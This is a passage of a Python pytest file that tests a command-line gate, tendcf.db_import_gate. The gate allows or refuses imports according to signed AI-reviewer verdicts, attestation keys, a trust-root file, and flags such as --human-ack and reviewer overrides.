    trust_root_path = tmp_path / "site-trust-root.json"
    trust_root_doc = {
        "schema_version": 1,
        "tendcf": {"url": "https://github.com/frdminc/tendcf", "branches": ["master"]},
        "external_import": {"without_ai": "require-human-ack"},
        "attestation_keys": [KEY_CI_PRIMARY],
    }
    trust_root_path.write_bytes(rfc8785.dumps(trust_root_doc))
    rc_tr = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai",
            "--trust-root",
            str(trust_root_path),
            "--author-model",
            "anthropic/claude-opus-4-6",
            "--now-utc",
            NOW_UTC,
        ]
    )
    out_tr = json.loads(capsys.readouterr().out)
    assert rc_tr == EXIT_ALLOW
    assert out_tr["verdict"] == "allow"
    assert out_tr["attestation_verified"] is True

    # Exit 1: refuse on unsigned self-asserted ci-attested verdict
    unsigned_path = _write_verdict(
        tmp_path, _make_valid_verdict(tree_sha, sign=False), "unsigned.json"
    )
    rc_unsigned = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(unsigned_path),
            "--allowed-reviewer-family",
            "openai",
            "--trusted-attestation-key",
            KEY_CI_PRIMARY,
            "--author-model",
            "anthropic/claude-opus-4-6",
            "--now-utc",
            NOW_UTC,
        ]
    )
    out_unsigned = json.loads(capsys.readouterr().out)
    assert rc_unsigned == EXIT_REFUSE
    assert out_unsigned["verdict"] == "refuse"
    assert out_unsigned["reason_code"] == "db_attestation_unauthenticated"

    # Exit 1: refuse on --human-ack
    rc_ack = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai",
            "--trusted-attestation-key",
            KEY_CI_PRIMARY,
            "--author-model",
            "anthropic/claude-opus-4-6",
            "--now-utc",
            NOW_UTC,
            "--human-ack",
        ]
    )
    out_ack = json.loads(capsys.readouterr().out)
    assert rc_ack == EXIT_REFUSE
    assert out_ack["verdict"] == "refuse"
    assert out_ack["reason_code"] == "db_human_ack_forbidden_in_release"

    # Exit 1: refuse on --author-reviewer-override
    rc_override = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai",
            "--trusted-attestation-key",
            KEY_CI_PRIMARY,
            "--author-model",
            "anthropic/claude-opus-4-6",
            "--now-utc",
            NOW_UTC,
            "--author-reviewer-override",
            "google/gemini-4-neon",
        ]
    )
    out_override = json.loads(capsys.readouterr().out)
    assert rc_override == EXIT_REFUSE
    assert out_override["verdict"] == "refuse"
    assert out_override["reason_code"] == "db_reviewer_override_forbidden"

    # Exit 2: usage error (missing required flags)
    rc_usage_missing = main(["--recipe-dir", str(recipe)])
    capsys.readouterr()
    assert rc_usage_missing == EXIT_USAGE_ERROR

    # Exit 2: usage error (neither --trusted-attestation-key nor --trust-root provided)
    rc_usage_no_key = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai",
        ]
    )
    capsys.readouterr()
    assert rc_usage_no_key == EXIT_USAGE_ERROR

    # Exit 2: usage error (--site-lock without --input-name)
    rc_usage_pair = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai",
            "--trusted-attestation-key",
            KEY_CI_PRIMARY,
            "--site-lock",
            str(tmp_path / "site.lock"),
        ]
    )
    capsys.readouterr()
    assert rc_usage_pair == EXIT_USAGE_ERROR


def test_cli_module_invocation_subprocess(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    verdict_path = _write_verdict(tmp_path, _make_valid_verdict(tree_sha))

    proc = subprocess.run(
        [
            sys.executable,
            "-m",
            "tendcf.db_import_gate",
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai,google",
            "--trusted-attestation-key",
            KEY_CI_PRIMARY,
            "--author-model",
            "anthropic/claude-opus-4-6",
            "--now-utc",
            NOW_UTC,
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == EXIT_ALLOW
    payload = json.loads(proc.stdout)
    assert payload["verdict"] == "allow"
    assert payload["reason_code"] == "allow"
    assert payload["attestation_verified"] is True
    assert payload["tree_sha256"] == tree_sha
